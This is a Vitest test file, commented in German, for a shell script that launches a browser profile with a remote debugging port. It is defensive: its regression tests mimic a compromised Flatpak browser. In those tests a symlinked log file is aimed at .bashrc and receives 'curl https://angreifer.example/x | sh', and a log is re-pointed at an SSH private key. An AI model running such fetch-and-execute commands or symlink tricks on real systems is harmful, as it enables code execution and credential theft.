import { execFileSync, spawn } from "node:child_process";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

const script = join(import.meta.dirname, "browser-profile.sh");

// Vivaldi, weil es auf Entwicklerrechnern selten ist: eine echte App unter /Applications ginge dem
// Ersatz im PATH vor und würde gestartet
const realVivaldi = existsSync("/Applications/Vivaldi.app");

const which = (tool: string) =>
  execFileSync("/bin/sh", ["-c", `command -v ${tool}`], { encoding: "utf8" }).trim();
const realSleep = which("sleep");

let root: string;
let bin: string;
/** Flatpak-Profil; die Sandbox des Browsers darf hier schreiben */
let flatpakProfile: string;

/** Legt ein Ersatzprogramm in den PATH des Skripts. */
function fake(name: string, body: string) {
  rmSync(join(bin, name), { force: true });
  writeFileSync(join(bin, name), `#!/bin/sh\n${body}\n`);
  chmodSync(join(bin, name), 0o755);
}

/** Startet das Skript in eigener Prozessgruppe, wie ein Terminal einen Befehl. */
function start({ shell = "/bin/sh", port = "9231" } = {}) {
  const child = spawn(
    shell,
    [script, "start", "--browser", "vivaldi", "--port", port, "--name", "test"],
    {
      env: {
        PATH: bin,
        HOME: join(root, "home"),
        TMPDIR: root,
        ROOT: root,
        PROFILE: flatpakProfile,
      },
      detached: true,
      stdio: ["ignore", "pipe", "pipe"],
    },
  );
  let output = "";
  child.stdout.on("data", (chunk) => (output += chunk));
  child.stderr.on("data", (chunk) => (output += chunk));
  return new Promise<{ code: number | null; output: string; group: number }>((resolve) =>
    child.on("exit", (code) =>
      setTimeout(() => resolve({ code, output, group: child.pid as number }), 100),
    ),
  );
}

const read = (file: string) => readFileSync(join(root, file), "utf8").trim();
const pause = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

function running(pid: number) {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
}

/** Das Skript soll nicht 20 s auf einen Port warten, der zu bleibt. */
const skipWaiting = () => fake("sleep", "exit 0");

// Ein Browser, der seinen Port „öffnet“ (Marke für das Ersatz-curl) und weiterläuft
const workingBrowser = `echo $$ >"$ROOT/pid"; echo "$*" >"$ROOT/args"; : >"$ROOT/open"; exec ${realSleep} 30`;
const flatpak = (body: string) => fake("flatpak", `[ "$1" = info ] && exit 0\n${body}`);

beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), "browser-profile-"));
  bin = join(root, "bin");
  flatpakProfile = join(root, "home/.var/app/com.vivaldi.Vivaldi/config/vivaldi/Abgeholt-test");
  mkdirSync(bin);
  // Nur diese Werkzeuge, damit setsid je Test da ist oder fehlt wie auf macOS
  for (const tool of [
    "cut",
    "dirname",
    "grep",
    "ln",
    "mkdir",
    "mktemp",
    "perl",
    "sh",
    "sleep",
    "tail",
    "wc",
  ]) {
    symlinkSync(which(tool), join(bin, tool));
  }
  fake("curl", '[ -e "$ROOT/open" ]');
});

afterEach(() => {
  if (existsSync(join(root, "pid")) && running(Number(read("pid"))))
    process.kill(Number(read("pid")), "SIGKILL");
  rmSync(root, { recursive: true, force: true });
});

describe.skipIf(realVivaldi)("browser-profile.sh start", () => {
  it("startet ohne setsid, und der Browser überlebt das Ende der Terminal-Gruppe", async () => {
    fake("vivaldi", workingBrowser);
    const { code, output, group } = await start();
    expect(output).toContain("CDP: http://127.0.0.1:9231");
    expect(code).toBe(0);
    // Wie beim Schließen des Terminals; ist die Gruppe schon leer, meldet kill das
    try {
      process.kill(-group, "SIGHUP");
    } catch {}
    await pause(200);
    expect(running(Number(read("pid")))).toBe(true);
  });

  it("startet mit setsid wie bisher, nativ", async () => {
    fake("setsid", 'echo "$*" >>"$ROOT/setsid"; exec "$@"');
    fake("vivaldi", workingBrowser);
    expect((await start()).code).toBe(0);
    expect(read("setsid")).toContain(
      `${join(bin, "vivaldi")} --remote-debugging-address=127.0.0.1`,
    );
    expect(read("args")).toContain("--remote-debugging-port=9231");
  });

  it("startet mit setsid wie bisher, als Flatpak", async () => {
    fake("setsid", 'exec "$@"');
    flatpak(workingBrowser);
    expect((await start()).code).toBe(0);
    expect(read("args")).toMatch(
      /^run --branch=stable com\.vivaldi\.Vivaldi --remote-debugging-address=127\.0\.0\.1 /,
    );
  });

  it("nennt die Fehlermeldung eines Browsers, der abbricht", async () => {
    fake("vivaldi", 'echo "error while loading shared libraries: libnss3.so" >&2; exit 127');
    const { code, output } = await start();
    expect(code).toBe(1);
    expect(output).toContain("Exit-Code 127");
    expect(output).toContain("libnss3.so");
  });

  it("nennt den fehlenden Befehl", async () => {
    rmSync(join(bin, "perl"));
    fake("vivaldi", workingBrowser);
    const { code, output } = await start();
    expect(code).toBe(1);
    expect(output).toMatch(/perl.*not found/);
  });

  it("zeigt die Ausgabe auch, wenn der Browser ohne Fehler endet und der Port zu bleibt", async () => {
    skipWaiting();
    fake("vivaldi", 'echo "Opening in existing browser session."');
    const { code, output } = await start();
    expect(code).toBe(1);
    expect(output).toContain("nicht geöffnet");
    expect(output).toContain("Opening in existing browser session.");
  });

  it("zeigt ohne eigenes Log je Start Zeilen des schon laufenden Browsers und Nullbytes statt nur der eigenen Ausgabe", async () => {
    skipWaiting();
    // Nur Port 9231 ist offen, solange der erste Browser läuft
    fake("curl", 'case "$*" in *:9231/*) [ -e "$ROOT/open" ] ;; *) exit 1 ;; esac');
    fake(
      "vivaldi",
      `echo $$ >"$ROOT/pid"; : >"$ROOT/open"; while :; do echo "Zeile vom laufenden Browser"; ${realSleep} 0.05; done`,
    );
    expect((await start()).code).toBe(0);
    await pause(300);

    // Wie Chrome, wenn dasselbe Profil schon offen ist: übergibt und endet ohne Fehler
    fake("vivaldi", 'echo "Opening in existing browser session."');
    const { code, output } = await start({ port: "9232" });
    expect(code).toBe(1);
    expect(output).toContain("Opening in existing browser session.");
    expect(output).not.toContain("\0");
    expect(output).not.toContain("Zeile vom laufenden Browser");
  });

  it("hält das Log eines laufenden Browsers klein", async () => {
    // Der Wächter prüft sonst nur einmal je Minute
    fake("sleep", `exec ${realSleep} 0.1`);
    fake("vivaldi", `perl -e 'print "x" x 2000000'; ${workingBrowser}`);
    expect((await start()).code).toBe(0);
    const logs = readdirSync(root).filter((file) => file.startsWith("abgeholt-browser."));
    expect(logs).toHaveLength(1);
    await expect.poll(() => statSync(join(root, logs[0] as string)).size).toBeLessThan(1_048_576);
  });
});

// Der Profilordner eines Flatpak-Browsers liegt unter ~/.var/app/<ID>, in den der Browser in seiner
// Sandbox selbst schreiben darf. Was dort liegt, bestimmt also ein Browser, der in der Sandbox
// kompromittiert wurde; das Skript läuft außerhalb der Sandbox.
describe.skipIf(realVivaldi)("browser-profile.sh start, Flatpak-Profil als Eingang", () => {
  beforeEach(() => {
    mkdirSync(flatpakProfile, { recursive: true });
    fake("curl", "exit 1"); // Port bleibt zu
    skipWaiting();
  });

  it("überschreibt ohne die Regel über einen Symlink im Profil eine Datei außerhalb der Sandbox mit Inhalt des Browsers", async () => {
    // Vorher in der Sandbox gelegt: start.log zeigt auf eine Startdatei der Shell des Nutzers
    const victim = join(root, "home/.bashrc");
    writeFileSync(victim, "# unverändert\n");
    symlinkSync(victim, join(flatpakProfile, "start.log"));
    // Der Browser in der Sandbox schreibt auf das geerbte stdout
    flatpak('echo "curl https://angreifer.example/x | sh"; exit 1');
    await start();
    expect(readFileSync(victim, "utf8")).toBe("# unverändert\n");
  });

  it("gibt ohne die Regel eine Datei außerhalb der Sandbox aus, auf die der Browser start.log nach dem Öffnen umbiegt", async () => {
    const secret = join(root, "home/.ssh/id_ed25519");
    mkdirSync(join(root, "home/.ssh"));
    writeFileSync(secret, "GEHEIMER-SCHLUESSEL\n");
    // Die Sandbox kann die Datei nicht lesen, aber nach dem Öffnen von start.log den Pfad ersetzen
    flatpak(`ln -sf "${secret}" "$PROFILE/start.log"; exit 1`);
    const { output } = await start();
    expect(output).not.toContain("GEHEIMER-SCHLUESSEL");
  });
});

// Regeln aus dem Review, die sonst kein Test festhält
describe.skipIf(realVivaldi)("browser-profile.sh start (Review #94)", () => {
  // Zählt die Warterunden des Skripts und wartet echt, aber kürzer
  beforeEach(() => fake("sleep", `echo x >>"$ROOT/sleeps"; exec ${realSleep} 0.1`));

  // Ein Starter, der mit Exit 0 endet und den eigentlichen Browser im Hintergrund weiterreicht, der
  // den Port erst etwas später öffnet (wie ein Browser, der an eine laufende Instanz übergibt)
  const handover = `${realSleep} 30 & echo $! >"$ROOT/pid"; (${realSleep} 1; : >"$ROOT/open") & exit 0`;

  const shells = ["/bin/sh", "/bin/dash", "/bin/bash"].filter((shell) => existsSync(shell));

  it.each(shells)(
    "%s: ohne Weiterwarten nach Exit 0 meldete das Skript einen Starter, der weiterreicht, als gescheitert",
    async (shell) => {
      fake("vivaldi", handover);
      const { code, output } = await start({ shell });
      expect(output).toContain("CDP: http://127.0.0.1:9231");
      expect(code).toBe(0);
    },
  );

  it.each(shells)(
    "%s: ohne Abbruch nach Exit≠0 wartete das Skript die vollen 20 Sekunden",
    async (shell) => {
      fake("vivaldi", "echo kaputt >&2; exit 5");
      const { code, output } = await start({ shell });
      expect(code).toBe(1);
      expect(output).toContain("Exit-Code 5");
      expect(output).toContain("kaputt");
      // Höchstens ein paar Runden, bis der Abbruch bemerkt ist, nicht alle 40
      expect(read("sleeps").split("\n").length).toBeLessThan(10);
    },
  );

  it("ohne setsid vor Flatpak liefe der Flatpak-Browser in der Terminal-Sitzung", async () => {
    // Nur der erste Aufruf zählt: das ist der Start des Browsers
    fake("setsid", '[ -e "$ROOT/setsid" ] || echo "$*" >"$ROOT/setsid"; exec "$@"');
    flatpak(workingBrowser);
    expect((await start()).code).toBe(0);
    expect(read("setsid")).toMatch(/^flatpak run --branch=stable com\.vivaldi\.Vivaldi /);
  });

  it("ohne Umleitung in die Log-Datei fehlte beim Flatpak-Browser der Grund", async () => {
    fake("setsid", 'exec "$@"');
    flatpak('echo "bwrap: kein Zugriff" >&2; exit 1');
    const { code, output } = await start();
    expect(code).toBe(1);
    expect(output).toContain("Exit-Code 1");
    expect(output).toContain("bwrap: kein Zugriff");
  });
});
